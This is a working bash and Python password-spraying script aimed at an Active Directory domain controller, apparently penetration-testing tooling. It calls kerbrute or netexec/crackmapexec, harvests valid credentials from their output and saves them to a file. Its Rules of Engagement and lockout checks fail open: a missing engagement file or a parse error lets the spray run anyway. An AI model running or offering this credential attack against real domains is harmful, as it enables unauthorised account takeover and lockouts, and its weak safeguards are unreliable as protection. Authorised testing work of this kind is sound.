#!/usr/bin/env bash
set -euo pipefail

# password_spray.sh - Password spray with RoE and lockout policy checks
# Usage: password_spray.sh <dc_ip> <domain> <userlist_file> <password> <output_dir>

usage() {
  cat <<EOF
Usage: $(basename "$0") <dc_ip> <domain> <userlist_file> <password> <output_dir>

Arguments:
  dc_ip         Domain Controller IP
  domain        AD domain name
  userlist_file File containing usernames (one per line)
  password      Password to spray
  output_dir    Directory to write results

IMPORTANT: Checks Rules of Engagement before execution.
Respects lockout policy from policy_audit output.
Tools: kerbrute, crackmapexec/netexec

Exit codes:
  0  Success
  1  Error
  2  Prohibited by RoE
  3  Unsafe lockout policy
EOF
}

if [[ $# -lt 5 ]]; then
  usage >&2
  exit 1
fi

DC_IP="$1"
DOMAIN="$2"
USERLIST="$3"
PASSWORD="$4"
OUTPUT_DIR="$5"
mkdir -p "$OUTPUT_DIR"

OUTPUT_FILE="${OUTPUT_DIR}/password_spray.json"
NOW="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"

if [[ ! -f "$USERLIST" ]]; then
  echo "[ERROR] User list file not found: ${USERLIST}" >&2
  exit 1
fi

echo "[password_spray] Pre-flight checks..." >&2

# --- RoE Check ---
# Look for engagement.json in parent directories
ENGAGEMENT_FILE=""
CHECK_DIR="$OUTPUT_DIR"
for i in $(seq 1 5); do
  if [[ -f "${CHECK_DIR}/engagement.json" ]]; then
    ENGAGEMENT_FILE="${CHECK_DIR}/engagement.json"
    break
  fi
  CHECK_DIR="$(dirname "$CHECK_DIR")"
done

python3 - "$DC_IP" "$DOMAIN" "$USERLIST" "$PASSWORD" "$OUTPUT_DIR" "$OUTPUT_FILE" "$NOW" "$ENGAGEMENT_FILE" <<'PYEOF'
import subprocess, json, sys, os, time

dc_ip = sys.argv[1]
domain = sys.argv[2]
userlist = sys.argv[3]
password = sys.argv[4]
output_dir = sys.argv[5]
output_file = sys.argv[6]
scan_time = sys.argv[7]
engagement_file = sys.argv[8]

result = {
    "dc_ip": dc_ip,
    "domain": domain,
    "scan_time": scan_time,
    "password_tested": password,
    "users_tested": 0,
    "valid_credentials": [],
    "roe_checked": False,
    "lockout_policy_checked": False,
    "findings": []
}

# 1. RoE Check
if engagement_file and os.path.isfile(engagement_file):
    try:
        with open(engagement_file) as f:
            engagement = json.load(f)
        result["roe_checked"] = True

        prohibited = engagement.get("rules_of_engagement", {}).get("prohibited_actions", [])
        if not isinstance(prohibited, list):
            prohibited = []

        for action in prohibited:
            action_lower = action.lower() if isinstance(action, str) else ""
            if "password_spray" in action_lower or "password spray" in action_lower or "brute" in action_lower:
                result["findings"].append({
                    "type": "roe_violation_prevented",
                    "severity": "info",
                    "description": f"Password spraying is prohibited by Rules of Engagement: {action}"
                })
                with open(output_file, 'w') as f:
                    json.dump(result, f, indent=2, ensure_ascii=False)
                print(json.dumps({"status": "blocked", "reason": "prohibited_by_roe"}))
                sys.exit(2)
    except (json.JSONDecodeError, KeyError):
        pass
else:
    print("[WARN] No engagement.json found. Proceeding with caution.", file=sys.stderr)

# 2. Lockout policy check
lockout_threshold = None
policy_file = os.path.join(output_dir, "policy_audit.json")
# Also check parent dirs
for depth in range(4):
    candidate = os.path.join(output_dir, *[".."] * depth, "policy_audit.json")
    candidate = os.path.normpath(candidate)
    if os.path.isfile(candidate):
        policy_file = candidate
        break

if os.path.isfile(policy_file):
    try:
        with open(policy_file) as f:
            policy = json.load(f)
        lockout_threshold = policy.get("password_policy", {}).get("lockout_threshold")
        result["lockout_policy_checked"] = True

        if lockout_threshold is not None and lockout_threshold > 0 and lockout_threshold <= 3:
            result["findings"].append({
                "type": "spray_unsafe_lockout",
                "severity": "warning",
                "description": f"Lockout threshold is {lockout_threshold}. Password spraying is too risky."
            })
            with open(output_file, 'w') as f:
                json.dump(result, f, indent=2, ensure_ascii=False)
            print(json.dumps({"status": "blocked", "reason": f"lockout_threshold_{lockout_threshold}"}))
            sys.exit(3)
    except Exception:
        pass

# 3. Execute spray
with open(userlist) as f:
    users = [line.strip() for line in f if line.strip() and not line.startswith("#")]
result["users_tested"] = len(users)

spray_tool = "none"
valid_creds = []

# Try kerbrute first
try:
    out = subprocess.run(["which", "kerbrute"], capture_output=True)
    if out.returncode == 0:
        spray_tool = "kerbrute"
        cmd = ["kerbrute", "passwordspray", "--dc", dc_ip, "-d", domain,
               userlist, password]
        out = subprocess.run(cmd, capture_output=True, text=True, timeout=120)

        for line in out.stdout.split("\n"):
            if "VALID LOGIN" in line.upper():
                # Extract username
                parts = line.split()
                for p in parts:
                    if "@" in p:
                        user = p.split("@")[0].strip()
                        valid_creds.append({"username": user, "password": password})
                        break
except Exception:
    pass

# Fallback to netexec/crackmapexec
if spray_tool == "none":
    for tool in ["netexec", "crackmapexec"]:
        try:
            out = subprocess.run(["which", tool], capture_output=True)
            if out.returncode != 0:
                continue
            spray_tool = tool

            cmd = [tool, "smb", dc_ip, "-u", userlist, "-p", password,
                   "-d", domain, "--continue-on-success"]
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=120)

            for line in out.stdout.split("\n"):
                if "[+]" in line or "STATUS_SUCCESS" in line.upper() or "(Pwn3d!)" in line:
                    # Parse "domain\user:password"
                    import re
                    m = re.search(r'[\\\\/](\S+?)[\s:]', line)
                    if m:
                        valid_creds.append({"username": m.group(1), "password": password})
            break
        except Exception:
            continue

result["spray_tool"] = spray_tool
result["valid_credentials"] = valid_creds

if valid_creds:
    result["findings"].append({
        "type": "valid_credentials_found",
        "severity": "critical",
        "description": f"Password spray found {len(valid_creds)} valid credential(s) with password '{password}'.",
        "accounts": [c["username"] for c in valid_creds]
    })

with open(output_file, 'w') as f:
    json.dump(result, f, indent=2, ensure_ascii=False)

print(json.dumps({"status": "ok", "tool": spray_tool,
                   "users_tested": len(users), "valid": len(valid_creds)}))
PYEOF

echo "[password_spray] Done. Results: ${OUTPUT_FILE}" >&2
